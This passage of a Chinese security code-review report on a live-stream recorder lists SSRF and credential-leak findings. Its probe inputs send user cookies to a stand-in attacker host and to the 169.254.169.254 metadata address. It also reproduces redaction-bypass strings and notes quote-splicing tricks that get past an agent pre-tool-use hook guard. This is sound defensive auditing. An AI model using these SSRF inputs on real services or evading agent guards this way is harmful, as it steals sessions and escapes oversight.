  - `sa.platform_of("http://127.0.0.1:8080/x/huya.com")` 返回 `'虎牙直播'`，`sa.platform_of("http://169.254.169.254/latest?huya.com")` 返回 `'虎牙直播'`。
  - 沿主链路真实参数（`record_once` 的 `cookies.get(platform_of(url))` 传入口径）调用 `sa.dispatch("http://169.254.169.254/latest?huya.com", cookies="huya_session=SECRET_MC")`，捕获到 `_fetch_html`/`http_request` 发起请求：
    ```
    URL = http://169.254.169.254/latest?huya.com
    Cookie = huya_session=SECRET_MC
    ```
    同理 `https://attacker.example/path?huya.com` 或带 `douyu.com`/`live.bilibili.com` 片段的内网 URL 均命中对应平台解析器并携带该平台用户 Cookie。
  - 上轮主线 S-01（`CODE_REVIEW_2026-12-26.md` S-01）因完全同类的「首请求在校验 host 前携带用户 Cookie」被定为**严重**并已修复（主线 5 平台加了官方域白名单、`async_req` 入口加了前置内网判定并有回归锁）；同一修复**未回灌到独立发行副本**（`AGENTS.md` 工程纪律明确「主线安全修复须核对 standalone 孪生副本」）。主控实测 standalone 现有 `_untrusted_stream_target_reason` 仅用于流地址候选与重定向，未保护平台解析首请求入口。
- **影响**：独立副本用户在房间配置中粘贴一条伪装成平台分享的恶意链接（路径或 query 含 `huya.com`/`douyu.com` 等字样即可），独立副本会先按子串认定平台、从配置取出用户对应平台登录 Cookie，并向攻击者 HTTPS 服务器或 `169.254.169.254`（云元数据）/`127.0.0.1` 内网服务**明文或 TLS 直连发出带 Cookie 的首个 HTTP 请求**（重定向守卫根本来不及触发）。攻击者无需劫持网络即可收取平台会话 Cookie；指向内网时还形成带自定义头的盲 SSRF 请求。
- **修复建议**：
  1. 在 `http_request`（`standalone:258`）与 `http_probe`（`:301`）入口、`urllib.request.Request` 构造之前统一前置调用 `_untrusted_stream_target_reason(url)`（非 http(s) 协议同样拒绝），命中即抛异常、一个字节都不发出。
  2. 将 `PLATFORM_RULES` 的匹配改为对 `urlsplit(url).hostname`（先 `rstrip(".")` 小写）做精确或 `.` 标签后缀匹配（如 `host == "huya.com" or host.endswith(".huya.com")`），禁止对整条 URL 做 `re.search` 子串分派。
  3. `resolve_huya`（及其余 `resolve_*` 平台解析器）在首请求前校验目标 host 属于本官方域族，否则剥离 `Cookie`（或仅对官方域发 Cookie），并对首跳短链解跳结果重新校验 host 后才允许携带凭据。
  4. 补独立副本反向回归锁：以 `http://127.0.0.1:8080/huya.com`、`http://169.254.169.254/latest?huya.com`、`https://evil.example.com/x?douyu.com` 调用 `record_once`/`dispatch` 且预填平台 Cookie，断言底层 opener 从未收到请求或请求头不含 `Cookie`（测试必须用记录列表断言，不要重蹈 M-45 被 `except` 吞断言的覆辙）。
- **修复成本**：低～中（入口闸与 host 匹配共约 30 行 + 反向用例）。
- **处置状态（2027-01-01）**：未修（只读审查）；可复跑判据见 §8.3-2。

---

## 4. 中等问题（M 组，同族已合并，共 54 项）

> **统一处置状态**：本节全部 54 项（M-01～M-54）均为**未修（2027-01-01，只读审查严禁修改源文件）**。每条均已给出文件路径、行号或行号范围、问题类型、严重度（中等）与修复建议；「主控复核」一栏记录主控亲自 Read 源码与独立运行探针的实测结果（区别于子代理单方断言）。所有标注「潜伏」的条目指当前调用链未在默认生产路径触发、但防线缺口真实存在，一旦接线即生效。

### M 组速查总表

| 编号 | 代表位置 | 类型 | 一句话问题 | 修复成本 |
| --- | --- | --- | --- | --- |
| M-01 | `src/utils.py:1144-1166,1182-1183` | 安全·凭据脱敏 | `mask_credentials` 对含 `@` 口令、JSON 转义引号/Unicode 键、Cookie 分号段漏抹 | 低～中 |
| M-02 | `src/logger.py:112-125,128` | 安全·凭据落盘 | patcher 只过 `message`，`logger.exception`/`opt(exception=)` 栈末行明文落盘 | 中 |
| M-03 | `src/spider.py:588,878,925` 及 7 处清单调用 | 安全·Cookie 外带 | 跨域 m3u8 拉取与抖音 HTML 兜底未按目标 host 剥 Cookie（首跳即外发） | 中 |
| M-04 | `src/spider.py:3085,3282-3284` | 安全·明文传输 | SOOP 两个 HTTP 端点明文携带用户 Cookie，响应 URL 亦经明文信道下发 | 低 |
| M-05 | `src/web_config.py:1272-1286` | 安全·校验绕过 | `update_config_line` 拼旧行尾/续行，落盘值偏离已校验值（host 可变内网） | 低 |
| M-06 | `src/spider.py:4217-4222,6063` 等 | 逻辑·路由误判 | 整串 URL `in url` 子串与无左边界正则做平台/参数路由 | 中 |
| M-07 | `src/spider.py` 尾斜杠 15 处等 | 缺陷·URL 提取 | 尾斜杠提取空房间 ID、漏剥 `#`、未 `quote` 致 `&` 参数走私 | 中 |
| M-08 | `src/spider.py:644-649` | 缺陷·契约差分 | `_inject_origin_urls` 硬编码 `&codec=`，无 query 地址拼坏且 `_is_h265` 失效 | 低 |
| M-09 | `src/web_api.py:1314-1319` | 缺陷·认证自锁 | `web_password` 只按 `pbkdf2_sha256$` 前缀判已哈希，畸形值令登录与 reauth 双锁死 | 低 |
| M-10 | `src/web_api.py:259,676-685` | 安全·会话失效 | Bearer token 全局共享不绑口令版本，外部改 `config.ini` 密码旧 token 不失效 | 中 |
| M-11 | `src/web_config.py:1134-1158` | 安全·敏感回显 | 脱敏键名正则与值形态漏 `cookie/session/auth/webhook` 等自定义键明文回显 | 低 |
| M-12 | `src/web_api.py:843-871`；`web_config.py:465-483` | 缺陷·资源泄漏 | SSE 计数在生成器启动前失败永久占位；DNS 超时线程无上限残留 | 中 |
| M-13 | `src/web_config.py:707-716`；`msg_push.py:347-353` | 缺陷·契约冲突 | SMTP 校验剥端口通过但落原文，`smtplib` 把 `host:port` 当主机名解析失败 | 低 |
| M-14 | `src/sync_http.py:90-96,433-469` | 安全·潜伏缺口 | `sync_http` 代理 `requests` 分支无逐跳内网守卫，剥头键判据与异步不同步（0 生产 importer） | 中 |
| M-15 | `src/proxy.py:176-179,335-354` | 缺陷·代理解析 | Linux/macOS 启用代理判据与取值不一致，坏 `http_proxy` 抛错阻断 `all_proxy` 回退 | 低 |
| M-16 | `pyrightconfig.json:61`；`tests/test_pyright_config_parity.py:18-25` | 门禁·假绿/非零退出 | 非法 `"license"` 键致 `basedpyright` 退 rc=3，配置同源锁测试 5/5 漏检 | 极低 |
| M-17 | `scripts/run_gates.py:263-286,414-416` | 安全·写守卫绕过 | `is_write_command` 漏 `python.exe`/路径解释器与 `&&` 复合命令 | 低 |
| M-18 | `scripts/run_gates.py:367-374,531-560,702-709` | 缺陷·超时治理 | 超时只杀直接子进程；Windows 超时二次无界 `communicate()`；pytest 超时错退 1 非契约 2 | 中 |
| M-19 | `scripts/sync_metadata.py:70-93,104-141` | 门禁·假绿 | `--check` 注释承诺比依赖集合却只比版本/README，依赖漂移不报警 | 低～中 |
| M-20 | `build_exe.py:390-417,521-559`；`README.md` | 缺陷·发布缺件 | 发布 zip 不含 README 承诺的 `StopRecording.vbs`（VBS 自身与三 exe 名称匹配） | 低 |
| M-21 | `build_exe.py:1815-1828,1997,2160` | 缺陷·资源无上限 | 上轮 M-09 残留：构建二进制下载体与两处 `tar` 解压无字节/成员数上限 | 中 |
| M-22 | `docker-compose.yaml:73-76`；`Dockerfile:167-188` | 缺陷·容器权限 | bind mount 遮蔽镜像属主，Linux 首启自动建目录归 root 致非 root 容器写失败 | 中 |
| M-23 | `.github/workflows/ci.yml:570-593,822-848` | 门禁·假绿 | 两处 pytest warnings 闸门只 tee stdout，stderr 告警在 rc=0 下绕过 | 低 |
| M-24 | `scripts/check_annotations.py:294,356,379` | 门禁·假绿 | JS 正则起点漏 `return` 等关键词与 HTML `<!--` 字符串误剥，逻辑改动判等价 rc=0 | 中 |
| M-25 | `scripts/smoke_test.py:319-334`（消费 `smoke_web.json`） | 门禁·假绿 | `expect_json` 遇非 object 合法 JSON 静默跳过断言，`passed=True` | 极低 |
| M-26 | `.github/workflows/build-release.yml:240-252,494-522` | 逻辑·数据破坏风险 | `release-guard` 无本轮新建判据，构建失败/skip 时可删既有正式 Release；预建 `draft:false` | 中 |
| M-27 | `src/config_io.py:74-86,263-296` | 并发·配置丢写 | 旧内存快照整份写回丢并发更新/清注释；锁外 `add_section` 抛 `DuplicateSectionError`；读失败反向覆盖磁盘 | 中 |
| M-28 | `src/config_io.py:418,433-440` | 安全·备份明文 | 备份脱敏把所有缩进行当续行，节首缩进敏感键明文进 `backup_config/` | 低 |
| M-29 | `main.py:1387-1450` | 缺陷·资源残留 | 弹幕 `stop()` 抛错致 ffmpeg 不终止/不注销/`recording` 不清且异常穿透 finally | 中 |
| M-30 | `main.py:1486-1506`（对照 `:1056-1079`） | 逻辑·零产物误判成功 | `_record_output_bytes` 的 `-1`（文件/分段不存在）被 `0 <=` 排除，rc=0 零产物仍报成功 | 极低 |
| M-31 | `main.py:4678,4698-4713` | 逻辑·退避覆盖 | 录制后重设 `count_time` 使 `<60` 恒真，`x=30` 覆盖刚加的 `+60s` 瞬时错误退避 | 低 |
| M-32 | `main.py:287-296`；`src/logger.py:51-58` | 缺陷·路径定位 | `_app_root`/`script_path` 用 `sys.argv[0]`，pip console_script 启动把配置/下载/二进制定位进 venv `Scripts` | 低 |
| M-33 | `src/utils.py:733-740`；`src/spider.py:6730`；`main.py:643-649,4810,4954` | 缺陷·导入副作用 | 库函数内 `import main` 触发顶层 atexit 杀 ffmpeg 回调/常驻备份线程/全局 `print` 替换 | 中 |
| M-34 | `src/stream_select.py:1302-1313,1458-1467,1490-1494` | 逻辑·选源误杀 | h265 `record_url` 过滤晚于 `last_resort` 计算，唯一非 h265 候选失去末位保护 | 低 |
| M-35 | `src/stream_select.py:399-405,714,729,762` | 缺陷·探针误杀 | HLS 探针以跳转前 URL 为基址拼相对分片，302 换路径/域后误杀可达源 | 低 |
| M-36 | `src/spider.py:4816-4828`；`main.py:2768`；`src/stream.py:1327-1329` | 逻辑·契约冲突 | 微博两组候选被当 6 画质档消费：纯 FLV 丢 `record_url`，非首档丢签名 query | 中 |
| M-37 | `src/spider.py:1563,3418,3475-3480,3971-3973,6808-6813` | 逻辑·假开播 | 5 平台在零有效流地址时仍返回 `is_live=True`，选源前发假开播推送后空转 | 中 |
| M-38 | `src/stream.py:594-615,663,834`；`src/spider.py:4631,5655` | 缺陷·类型边界 | `play_url_list` 元素未过滤；`stream.py` 单条脏数据漏捕 `AttributeError` 致整房判离线或假 URL | 中 |
| M-39 | `src/spider.py:596-605` | 缺陷·清单解析 | `get_play_url_list` 对绝对行无扩展名过滤，媒体清单 `.ts` 分片被当作画质候选返回 | 低 |
| M-40 | `rust/src/lib.rs:898-932` vs `src/platforms/_tars.py:88-115` | 缺陷·Rust 差分 | Rust Tars `skip` 未同步负长度拒绝，注释仍声称「与 Python 一致」，双路径对畸形帧分裂 | 中 |
| M-41 | `rust/src/lib.rs:178-179,739-745`；`src/stream_select.py:630-656` | 缺陷/安全·差分 | Rust `is_valid_ipv6` 滤空组误判非法地址，`is_same_probe_scope` 不抛契约 `ValueError` 而走保留 Cookie 分支 | 中 |
| M-42 | `scripts/agent_hook_guard.py:122-126,365-387` | 安全·守卫绕过 | 引号拼接 `lo"gs`/`sc"ripts"` 绕过受保护目录拦截；`uv pip install --reinstall` 绕过批量重装守卫 | 低 |
| M-43 | `scripts/agent_hook_guard.py:141-148,435` | 缺陷·ReDoS | `_RECURSIVE_FORCE_RE` 相邻 `[^\n]*` 呈 O(n²) 回溯，长命令阻塞同步 PreToolUse 钩子 | 低 |
| M-44 | `StopRecording.vbs:348-369,376-392`（UTF-16 行号） | 逻辑·误杀进程 | `ContainsAtWordBoundary` 只验左边界，注释承诺的右边界缺失，可误杀相似目录下无关 ffmpeg | 低 |
| M-45 | `tests/test_review_20261226_regressions.py:74-79,110-113,198-211` | 测试·回归锁假绿 | 上轮新增回归锁 4 处断言过弱（S-01 内网锁断言被 `except` 吞成恒真等） | 低 |
| M-46 | `config/URL_config.ini:1-15`；`.gitignore:219`；`AGENTS.md:22` | 安全·凭据/隐私误提交 | 运行时 `URL_config.ini` 仍被 git 跟踪，与「须保持忽略」红线冲突，`commit -a` 可提交真实房间清单 | 极低 |
| M-47 | `src/gui_qt/settings_dialog.py:159-179` | 缺陷·配置覆盖 | 高级设置保存只拦 `conflict` 漏 `reload`，外部刚写入的新凭据被旧编辑器文本覆盖 | 低 |
| M-48 | `src/ui_theme.py:68-72`；`src/ui_scale.py:79-82`；`main_window.py:457,461` | 缺陷·启动崩溃 | 偏好读取漏捕 `UnicodeDecodeError`，GBK 保存过 `config.ini` 后 GUI 构造即抛错崩溃 | 极低 |
| M-49 | `src/gui_qt/recorder.py:139-142,402-407,417-421` | 缺陷·误杀进程 | 自然结束回收不清 `_cleanup_target_pid`，退出清理对陈旧 PID 执行树杀可能误伤复用进程 | 低 |
| M-50 | `src/gui_qt/recorder.py:425-466`（`:465`） | 缺陷·输出停滞 | 子进程输出攒满 10 行才投递且无空闲 flush，常规静默期 GUI 日志长时间 0 更新似卡死 | 低 |
| M-51 | `src/gui_qt/main_window.py:469-470,691-736` | 缺陷·偏好失效 | 启动只回填字体下拉显示值，不注册字体文件也不应用所选 family，重启后字体偏好从不生效 | 低 |
| M-52 | `scripts/douyin_live_recorder_standalone.py:215-219,298` | 安全·跨源剥头/脱敏 | 独立副本跨源重定向未剥 Cookie，拦截异常又把含 query token 的 `newurl` 写进日志（M-03 未回灌） | 低 |
| M-53 | `scripts/douyin_live_recorder_standalone.py`（`_registrable_domain_lite`） | 安全·域判差分 | `_registrable_domain_lite` 漏二级公共后缀表，`com.cn`/`co.uk` 跨注册域误判同域保留 Cookie | 低 |
| M-54 | `scripts/douyin_live_recorder_standalone.py:337-346,2280,2288,2368,2373` | 安全·凭据入日志 | `host_of` 未剥 `user:pass@` 且 4 处日志直插未 `strip_query` 的原始 `{url}`，口令/签名 token 落盘 | 低 |

---

### 4.1 凭据、脱敏与注入/SSRF 面（M-01～M-08）

#### M-01 `mask_credentials` 多形态绕过与局部误抹族
- **位置 / 类型**：`src/utils.py:1144-1166`（`_SECRET_HEADER_RE`、`_SECRET_JSON_RE`）与 `:1182-1183`（`_PROXY_CREDENTIAL_RE`、`_BARE_PROXY_CREDENTIAL_RE`）| 安全（凭据脱敏缺口）/ 中等。
- **主控复核实测**（从 `src/utils.py` 直接调用 `mask_credentials`）：
  | 输入（合成标记值） | 实际输出 | 泄漏/副作用点 |
  | --- | --- | --- |
  | `http://user:p@ss@proxy.example.com:8080/live.flv` | `http://***@ss@proxy.example.com:8080/live.flv` | 口令含未编码 `@` 时只抹到首个 `@`，尾部 `ss` 明文残留 |
  | `{"token":"abc\"defSECRET"}` | `{"token":***defSECRET"}` | `_SECRET_JSON_RE` 值段写 `[^"]*`，在转义引号 `\"` 处提前闭合，`defSECRET` 残留 |
  | `{"\u0074oken":"SECRETVAL_XYZ"}` | 原样不变 | 键名用 JSON `\u` 转义（`\u0074` = `t`）即完全绕过键名匹配 |
  | `Cookie: foo=1; nonsecretname=SECRET123; sessionid=abc` | `Cookie: ***; nonsecretname=SECRET123; sessionid=***` | 头值段 `[^;\r\n...]+` 遇第一个 `;` 停止，后续不在 `_SECRET_KEYS` 名单里的 Cookie 段明文保留 |
  | `error at 10:20@example.com failed` | `error at ***@example.com failed` | `_BARE_PROXY_CREDENTIAL_RE`（无 scheme 代理正则）误抹正常时间戳/邮箱样式文本，损坏排障上下文（无 ReDoS，实测 80KB 串线性 ~30ms） |
- **影响**：虽然 `logger.py` 已新增 patcher 对 `record["message"]` 统一过码，但过码函数本身的上述缺口会让代理口令尾段、转义 JSON 凭据与 Cookie 分段在日志/控制台/`web_console.log` 中长期明文留存；误抹分支则降低排障可读性。
- **修复建议**：① `_PROXY_CREDENTIAL_RE` 改为匹配到 authority 内**最后一个** `@` 前（`r"(?i)(://)[^/\s]*@"`，注意以 `/` 或空白截断 authority）；② `_SECRET_JSON_RE` 字符串值改 `"(?:\\.|[^"\\])*"` 并考虑对日志中合法 JSON 片段优先做解析级键值脱敏兜底；③ 识别 `Cookie:`/`Set-Cookie:` 头时按整行处理并逐 `;` 段对 `k=v` 做键值掩码；④ `_BARE_PROXY_CREDENTIAL_RE` 尾部补主机/端口边界或排除纯数字时间形态，补 5 组反向棘轮用例。
- **修复成本**：低～中。

#### M-02 `logger.py` 统一 patcher 不覆盖 `logger.exception` 与 `opt(exception=)` 的异常栈文本，口令与 Cookie 明文落盘
- **位置 / 类型**：`src/logger.py:112-125`（`_room_patcher` 只改 `record["message"]`）、`:128`（`custom_format` 不含 `{exception}`）；活跃触发点 `src/spider.py:897`、`:1093`（`logger.exception`），`src/web_api.py:409,411`（`logger.opt(exception=exc).warning/error`）| 安全（敏感信息入日志）/ 中等。
- **主控复核实测**：用 `src.logger` 的真实 loguru logger 接 `io.StringIO` sink（生产格式配置、无 `{exception}` 占位符），抛出含合成代理口令 `http://user:SuperSecretPass123@proxy.local:8080` 与 `sessionid=SecretCookieVal987` 的 `ValueError` 后调 `logger.exception("fetch failed token=tokSecret123456")`。输出为：
  ```
  fetch failed token=***
  Traceback (most recent call last):
    ...
  ValueError: proxy=http://user:SuperSecretPass123@proxy.local:8080
  ```
  message 中的 `token=` 已被掩成 `***`，但 traceback 末行的 `SuperSecretPass123` 与异常消息里的 Cookie **逐字明文存在**（`contains == True`）。原因：loguru 在 patcher 执行之后、按 handler format 输出时另行拼接 `record["exception"]`（`(type, value, tb)` 元组）的 traceback，patcher 改 `message` 根本触及不到它。
- **影响**：`main.py` 大量 `logger.warning(..., e=e)` 走 message 已能被 patcher 盖住（上轮 M-01 已部分缓解），但凡走 `logger.exception` / `opt(exception=exc)` 的异常，其 `str(exc)`（常内嵌代理 URL 口令、带签名 URL query 或 Cookie）都会绕过脱敏写入 `logs/streamget.log` 等轮转日志并保留多份；上轮 `utils.py:1191-1193` 声称「patcher 治本另案待办」的注释也因此只兑现了一半（另见 L-03 过期注释）。
- **修复建议**：在 `_room_patcher` 中检测 `record["exception"] is not None`，复制异常值（或构造同类型轻量异常对象）把 `args` 中字符串过 `_mask_log_message`，重组 `record["exception"]` 元组；或在 handler 层用 format 函数/包装 sink 对最终格式化整行文本统一过 `mask_credentials`（注意保护已掩码 `***` 幂等性，`_SECRET_HEADER_RE` 已有 `(?!\s*\*\*\*)` 前瞻）。补「`logger.exception` 输出不含异常 message 中代理口令」的真实 loguru sink 回归测试（替代现有只测 message 的用例）。
- **修复成本**：中。

#### M-03 跨域 m3u8 拉取与抖音 HTML 兜底首请求携带用户 Cookie（7 处清单调用 + 抖音 web 两处兜底）
- **位置 / 类型**：
  - 收口点 `src/spider.py:588`（`get_play_url_list` 原样 `await async_req(url=m3u8, ..., headers=header, ...)` 透传调用方头）及 7 处平台调用点 `src/spider.py:3611`（PandaTV）、`:3772`（WinkTV）、`:3968-3970`（Flextv）、`:5063`（Twitch）、`:5524`（ShowRoom）、`:6016`（CHZZK）、`:6608`（YouTube）——平台名归属由主控用 AST `FunctionDef` 区间逐一核定（纠正子代理把 `:3772` 称为 YouTube 的归属误差，`:3772` 实为 WinkTV）。
  - 抖音 `src/spider.py:794`（`headers["cookie"] = cookies` 小写键）与 `:878`（API 失败回退 `await async_req(url=url, ..., headers=headers)` 直接用原始输入 `url`）、同型 `:925`；调用侧约束注释见 `:800-808`（`web_rid` 从 path 末段提取，未校验 host 属于抖音域）。
  - 类型：安全（跨域/首请求凭据外带）/ 中等。
- **主控复核实测**（禁外网 socket 守卫 + monkeypatch `spider.async_req` 捕获入参）：
  1. 调 `get_play_url_list("https://external-cdn.example.com/hls/master.m3u8", header={"Cookie": "SAPISID=GOOGLE_SECRET"})`，捕获到请求 `('https://external-cdn.example.com/hls/master.m3u8', 'SAPISID=GOOGLE_SECRET')`——外部域首跳即收到完整 Cookie。`async_req` 现有的 `strip_cross_origin_credentials` 只在收到带 `Location` 的跨源重定向**响应之后**剥头，救不了第一跳。
  2. 调 `get_douyin_web_stream_data("https://evil.example.com/12345", cookies="sessionid=SECRET_DY")`（桩 `async_req` 前两次官方 API 返回空串触发 HTML 兜底），捕获 3 次请求，第 3 次为 `('https://evil.example.com/12345', 'sessionid=SECRET_DY')`（小写 `cookie` 头，首轮探针按大写 `Cookie` 取值未显示，主控改小写复核确认外带）。另 `:925` 的 HEVC 补抓同样用 `url` 原值 + 同一 `headers`。
- **影响**：① m3u8 播放列表 URL 常来自接口响应（如 YouTube `hlsManifestUrl` 落在 `googlevideo.com`、各 CDN 自有域），跨域清单或接口被投毒返回的攻击者 URL 会在**首跳直接收到平台会话 Cookie**（YouTube/CHZZK/Flextv/ShowRoom/咪咕等配置了 Cookie 的平台）。② 抖音解析函数自身没有像 S-01 整改后 5 平台那样的函数内 host 白名单，主循环 `main.py` 的 `_match_host("douyin.com")` 标签边界虽缓解常规主分派，但任何直调该函数、二次解析入口或未来路由改动都会把抖音 Cookie 送到任意域。
- **修复建议**：在 `get_play_url_list` 本体（`:588` 前）按 `urlsplit(m3u8).hostname` 对调用方平台 Cookie 域后缀做白名单，非官方 Cookie 域一律剔除 `Cookie`/`cookie` 与 `Authorization`（保留必要 UA/Referer）；抖音 `get_douyin_web_stream_data` / `get_douyin_app_stream_data` 入口校验 `_douyin_host(url)` 属于 `douyin.com` 域族，非官方域直接返回参数错误且不携带凭据请求。
- **修复成本**：中。

#### M-04 SOOP 平台接口与 CDN 分配接口走明文 HTTP 并携带用户登录 Cookie
- **位置 / 类型**：`src/spider.py:3085`（`url2 = "http://livestream-manager.sooplive.co.kr/broad_stream_assign.html?..."`）、`:3264-3265`（`headers["Cookie"] = cookies`）、`:3282-3284`（`url2 = "http://api.m.sooplive.co.kr/broad/a/watch"`，`await async_req(url=url2, ..., headers=headers, data=data, abroad=True)`）、`:3415-3418`（后续 `get_url_list(m3u8_url)` 用响应给出的 `view_url` 拉清单）| 安全（明文传输凭据 CWE-319）/ 中等。
- **主控复核**：主控 Read 核实以上 URL 均为硬编码 `http://` 且 `headers` 含用户 `Cookie`，并 Grep 核实 `src/async_http.py` **不存在**把 `http://` 自动升级为 `https://` 的逻辑——首次 TCP HTTP 请求的报文头里就包含明文 Cookie（即便服务端随后 302 到 HTTPS，初始明文 HTTP 请求头已在链路上暴露）。同时攻击者可篡改明文响应中的 `broad_no`、`hls_authentication_key` 和 `view_url` 返回值。
- **影响**：使用 Wi-Fi、运营商链路或透明代理的中间人可被动嗅探 SOOP 登录 Cookie；主动中间人还可伪造 `view_url` 把后续流请求引到攻击者服务器。
- **修复建议**：两端点优先改 `https://`（线上是否支持 HTTPS 未联网实测，整改前需真机确认；若支持则直接切 HTTPS 并补单测断言不再请求 `http://api.m.sooplive.co.kr`）；若某端点确实只支持 HTTP，则该请求**禁止携带用户 Cookie**（游客参数/无凭据请求），且对响应下发的 `view_url` 强制 `https` + SOOP 官方域后缀校验。并检查 `:3305` 一带 `view_url` 拉清单是否复用了含 Cookie 的 `headers`（M-03 收口后可自动覆盖）。
- **修复成本**：低（切换 scheme + 核验线上可达性）。

#### M-05 Web `update_config_line` 拼接旧行尾字符串与保留缩进续行，落盘值偏离已通过校验的 `value`
- **位置 / 类型**：`src/web_config.py:1272-1286`（`:1279` `inline_comment = old_tail[_q_end + 1 :]`，`:1283` `f"{prefix}{value}{inline_comment}{eol}"`，`:1286` 非替换行原样 `new_lines.append(line)` 保留旧键的缩进续行）；上游调用 `src/web_api.py:1308`（先 `validate_config_target(section, key, value)` 校验新值）→ `:1324`（写拼接后的行）| 安全/缺陷（校验值与落盘值不一致）/ 中等。
- **主控复核实测**（临时 INI 文件 + 真实 `update_config_line` + `configparser(utf-8-sig)` 读回）：
  - 旧行 `k = "x"@127.0.0.1`，写入新值 `value = "https://public.example.com"`：`update_config_line` 返回 True，落盘文本为 `k = https://public.example.com@127.0.0.1`，`configparser` 读回 `'https://public.example.com@127.0.0.1'`，`urlsplit(val).hostname == '127.0.0.1'`！因为引号后的 `@127.0.0.1` 不以 `#`/`;` 开头也被当成 `inline_comment` 拼回了新值末尾。
  - 旧键含缩进续行时，更新后 `configparser` 读回 `'newtoken\ncontinuationSECRET=secret'`——续行内容也被拼入新值。
- **影响**：`validate_config_target` 明明校验通过了调用方给的 `value`，真正写进 `config.ini` 并被后续 `read_web_config`/主进程消费的却是**拼接了旧尾巴的旧值变体**。用户原有带引号+尾部的配置、或被外部预先写入畸形尾部的键，在修改推送 webhook、代理或 SMTP 相关配置时，落盘后的目标 host 可与校验时判定的 host 完全不同（可变成 `127.0.0.1`），绕过了出站目标 SSRF 校验的保证。普通 INI 多行值更新也同样发生「新值被污染上旧续行」的功能错误。
- **修复建议**：替换首行只写 `f"{prefix}{value}{eol}"`（若确需保留行内注释，必须严格限定注释以 ` #` 或 ` ;` 起始且不含换行，并改用规范注释分隔；同时记录旧键行缩进宽度，跳过后续**严格深于该缩进**的续行），写盘后按目标键重解析一次并与写入值比对，不一致即判失败。
- **修复成本**：低。

#### M-06 平台整串 URL `in url` 子串路由与无左边界参数正则误判（5 组位置）
- **位置 / 类型**：`src/spider.py:4217-4222`（`if "mcid" in url:` + `re.search("mcid=(.*?)(?=&|#|$)", url)`）、`:6063`（`is_haixiu = "haixiutv" in url`）、`:6298`（`if "catshow" in url:`）、`:6403`（`if "live.shopee" not in url and "uid" not in url:`）、`:6454`（`if "live.shopee" in url:`）| 逻辑（分支路由误判）/ 中等。
- **主控复核**：Read 核实 5 处源码均对整条 URL（含路径、全部 query 值）做裸子串判断；正则 `"mcid=(.*?)(?=&|#|$)"` 无 `(?<![A-Za-z0-9_])` 左键边界。主控在 URL `...?castId=REAL123&submcid=1` 上运行同一正则，`group(1)` 实测返回 `'1'`（命中了 `submcid` 的尾缀而不是 `castId`）。P04 的内存桩同时实证了另外两路：`https://shp.ee/abcuidxyz` 短链随机码含 `uid` 导致跳过解跳全程 0 请求返回离线；`.../room/7788?from=haixiutv` 走错分支请求 `service.haixiutv.com` 并配错签名。
- **影响**：URL 其它参数名/值或短链随机码里偶然包含目标子串时走错解析分支、提取错主播 ID 或漏解短链，导致在播房间被静默判离线或请求错平台 API。
- **修复建议**：平台判断一律取 `urlsplit(url).hostname` 做精确或 `.` 后缀匹配（复用 `_match_host` 同类标签边界 helper）；query 参数统一 `urllib.parse.parse_qs(urlsplit(url).query)` 或正则补 `(?<![A-Za-z0-9_])` 左边界；短链域名判定先于短链码内容判断。
- **修复成本**：中。

#### M-07 房间 ID 手工 `split` 提取与未 `quote` 拼接族：尾斜杠空 ID、片段混入与 `&` 参数走私
- **位置 / 类型**：`src/spider.py` | 缺陷（空值/参数注入拼接）/ 中等。
  - **尾斜杠提取空 ID**（`url.split("?")[0].rsplit("/", maxsplit=1)[-1]` 未先 `rstrip("/")`）：Grep 精确命中 15 处 `url.split("?")[0]` 形态位置——`:3683,3723,4933,4994,5712,5818,5989,6059,6201,6249,7249`（以及类似 `:2893`、`:3841`、`:3891` 基于 `split("/live")[0]` / 变体提取的 `:5097,5937`，共 17 处 `rsplit` 点，其中 11 处与 P04 列举对应；主控列出全部 Grep 命中供复核）。浏览器地址栏复制的房间链接大量自带末尾 `/`。
  - **片段/参数未剥离**：`_safe_extract_id`（`:210`）`url.split("?")[0].rstrip("/")` 未剥 `#fragment`；`Bigo` `:2890-2893` `else` 分支仍用 `url.split("&h=")[-1]`（主分支 `:2884-2886` 已改 `parse_qs` + `rstrip("/")`，此 `else` 漏改未对齐）。
  - **未 `quote` 裸拼 query/路径代表**：`src/spider.py:1924`（`room_id=`）、`:4790`（`live_id=`）、`:5295`（`relateid=`）、`:6250`（`room_id=`）、`:7127`（`roomNumber=`）与 `:6202,6218`（路径段）、`:7267`（`golive+{anchor_name}`）等 20+ 处（完整 grep `{room_id}` 命中已核）。另有 `:4719` 百度先 `rsplit(".")` 剥扩展名未先剥 query 放 L-04。
- **主控复核实测**：
  - 调用浪Live 函数 `get_langlive_stream_url`（`:6249` 所在函数，行号经主控 AST 确认）输入 `"https://www.lang.live/12345/"`（尾斜杠），捕获到发出的 API 请求为 `https://api.lang.live/langweb/v1/room/liveinfo?room_id=`（**`room_id` 为空串**）。
  - 输入 `"https://www.lang.live/room&extra=1"`，捕获请求为 `https://api.lang.live/langweb/v1/room/liveinfo?room_id=room&extra=1`——额外的 `extra=1` 被当作独立 query 参数走私进平台接口。
  - 调 `spider._safe_extract_id("https://live.bilibili.com/12345#frag")` 返回 `'12345#frag'`（fragment 混入房间号）。
- **影响**：最常见形态的「带尾斜杠主页链接」在十余个平台解析器中静默提取空房间 ID、请求空参接口后按「未开播」空转；ID 含 `&`/`#`/`..` 时污染 API 参数或改写路径。属典型的输入规范化缺失。
- **修复建议**：全部末段提取统一改走修复后的 `_safe_extract_id`（内部用 `urlsplit(url).path.rstrip("/").rsplit("/", 1)[-1]`，天然剥 fragment/query/尾斜杠，提取为空显式报错）；Bigo `h` 参数在 `else` 分支同样用 `parse_qs(urlsplit(url).query)` 优先回退路径；URL query 插值改 `urllib.parse.urlencode`、路径段插值改 `urllib.parse.quote(value, safe="")`。
- **修复成本**：中（可用统一 helper 一次收敛大半）。

#### M-08 `_inject_origin_urls` 硬编码 `&codec=` 未判分隔符与编码（M-14 孪生差分未回灌）
- **位置 / 类型**：`src/spider.py:644-649`（`"ORIGIN": hls_s + "&codec=" + origin_hls_codec` 及 `flv_s + "&codec=" + origin_hls_codec`）；对照孪生 `src/stream.py:605-609`（已用 `_sep = "&" if urllib.parse.urlsplit(url_value).query else "?"` + `urllib.parse.quote(v_codec, safe="")`）| 缺陷/逻辑（URL 拼接与下游契约破坏）/ 中等。
